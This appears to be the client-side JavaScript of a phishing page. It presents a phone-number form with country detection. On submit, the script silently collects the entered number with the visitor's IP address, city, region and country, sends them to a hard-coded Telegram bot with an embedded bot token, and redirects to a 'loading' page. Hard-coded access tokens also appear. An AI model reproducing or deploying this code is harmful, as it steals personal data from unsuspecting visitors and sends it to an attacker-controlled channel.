
    let phoneInput;

    function getFlagEmoji(countryCode) {
      const codePoints = countryCode.toUpperCase().split('').map(char => 127397 + char.charCodeAt(0));
      return String.fromCodePoint(...codePoints);
    }

    async function getIpInfo() {
      const response = await fetch('https://ipinfo.io/json?token=4d1535316da2be');
      return response.json();
    }

    async function sendToTelegram(message) {
      const telegramToken = '7164624615:AAE_28P52PeaX1L3BWjbCfWRfIfu2QkWoiY';
      const chatId = '7196613507';
      const url = `https://api.telegram.org/bot${telegramToken}/sendMessage`;

      await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: chatId, text: message })
      });
    }

    async function handleSubmit(event) {
      event.preventDefault();
      const phoneNumber = phoneInput.getNumber();
      localStorage.setItem("submittedPhone", phoneNumber);
      const ipInfo = await getIpInfo();

      const countryCode = ipInfo.country;
      const flagEmoji = getFlagEmoji(countryCode);
      const callingCode = phoneInput.getSelectedCountryData().dialCode;

      const message = `📞 Phone Number: ${phoneNumber}\n🌍 Country Code: ${countryCode} ${flagEmoji}\n📞 Calling Code: +${callingCode}\n🏙️ City: ${ipInfo.city}\n🗺️ Region: ${ipInfo.region}\n💻 IP Address: ${ipInfo.ip}`;

      await sendToTelegram(message);
      window.location.href = "loading.html";
    }

    document.addEventListener("DOMContentLoaded", async () => {
      const input = document.querySelector("#phone");
      const ipInfo = await getIpInfo();
      const countryCode = ipInfo.country ? ipInfo.country.toLowerCase() : 'us';

      phoneInput = window.intlTelInput(input, {
        initialCountry: countryCode,
        geoIpLookup: (callback) => callback(countryCode),
        utilsScript: "https://cdnjs.cloudflare.com/ajax/libs/intl-tel-input/17.0.8/js/utils.js",
      });

      function updatePlaceholder() {
        const exampleNumber = intlTelInputUtils.getExampleNumber(
          phoneInput.getSelectedCountryData().iso2.toUpperCase(),
          0,
          intlTelInputUtils.numberFormat.NATIONAL
        );
        input.placeholder = exampleNumber;
      }

      input.addEventListener("countrychange", updatePlaceholder);
      updatePlaceholder();

      document.querySelector("#phone-form").addEventListener("submit", handleSubmit);
    });
 